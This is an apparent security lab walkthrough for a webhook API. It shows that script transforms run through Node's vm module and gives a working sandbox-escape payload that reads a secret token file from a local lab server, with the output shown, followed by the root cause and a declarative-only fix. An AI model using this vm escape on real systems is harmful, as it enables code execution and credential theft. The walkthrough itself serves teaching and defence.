# Walkthrough: Webhook transforms (REST-09)

**Engine:** node:vm on Node.js 22 (worker `api-webhook-transform`) · **Account:** `priya.raman` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. Test a webhook

Sign in as `priya.raman` and copy the key from **My account → API access**. `/api/openapi.json` documents
`POST /webhooks/{name}/test` with `transform` as a string: `standard`, `flat`, `minimal` or `slack`.

```bash
curl -s http://127.0.0.1:8580/api/v2/webhooks/erp-sync/test -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"event":"invoice.paid","transform":"flat"}' | jq -c .
```

```json
{"delivered":false,"event":"invoice.paid","request":{"body":{"amount":1251.88,"currency":"GBP","customer":"Quayside Interiors","event":"invoice.paid","invoice_number":"INV-2026-0173","method":"CHAPS","paid_at":"2026-12-03T13:07:00Z"},"headers":{...},"method":"POST","url":"https://erp.kestrelridge.example/hooks/nexaflow/payments"},"webhook":"erp-sync"}
```

## 2. Not only strings

The configured webhooks show that a transform can be more than a name:

```bash
curl -s http://127.0.0.1:8580/api/v2/webhooks -H "X-API-Key: <your key from /account>" | jq -c '.webhooks[] | {name, transform}'
```

```
{"name":"erp-sync","transform":"standard"}
{"name":"finance-chat","transform":"slack"}
{"name":"warehouse-dispatch","transform":{"source":"({ reference: data.request_number, department: data.department, value: data.amount })","type":"script"}}
```

Sending an object with another type confirms the API takes objects too:

```bash
curl -s http://127.0.0.1:8580/api/v2/webhooks/erp-sync/test -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"transform":{"type":"compact"}}'
# {"error":{"code":"invalid_transform","message":"The transform type is not supported. Use pick or rename."}}
```

## 3. A script transform runs

```bash
curl -s http://127.0.0.1:8580/api/v2/webhooks/erp-sync/test -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d '{"transform":{"type":"script","source":"({ event, total: data.amount * 2 })"}}' | jq -c .request.body
```

```json
{"event":"invoice.paid","total":2503.76}
```

The script's last value became the delivery body: the API runs JavaScript sent in a JSON object.

## 4. Leave the vm context

The script runs in `vm.runInNewContext`, a new global object in the same process. `this` is that global, and
its `constructor` comes from the host, so `this.constructor.constructor` is the host's `Function`:

```bash
curl -s http://127.0.0.1:8580/api/v2/webhooks/erp-sync/test -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" \
  -d "{\"transform\":{\"type\":\"script\",\"source\":\"this.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token','utf8')\"}}" | jq -c .
```

```json
{"delivered":false,"event":"invoice.paid","request":{"body":"0a9a0e66f9e5f3cbc26024525fc5b711\n","headers":{...},"method":"POST","url":"https://erp.kestrelridge.example/hooks/nexaflow/payments"},"webhook":"erp-sync"}
```

The body is the 32-hex node token of the webhook service, and the lab page reports *The rendering node's
private token was read and returned by webhook.test*.

## 5. Why it works

NexaFlow accepts `transform` as a string *or* an object and passes it on. `vulnerableTest()` runs an object of
type `script` with `vm.runInNewContext(source, {event, data}, {timeout: 1000})`. node:vm separates global
variables, not privileges: objects created by the host lead back to the host's `Function`, and through it to
`process` and `require`.

## 6. The fix

Switch to the patched build and repeat step 4: `422 {"error":{"code":"invalid_transform","message":"The transform
type is not supported. Use pick or rename."}}`. `secureTest()` knows only the named transforms and the declarative
`pick` and `rename` objects, which select or rename fields; no JavaScript is run. Step 1 and
`{"transform":{"type":"pick","fields":["invoice_number","amount"]}}` work in both builds.
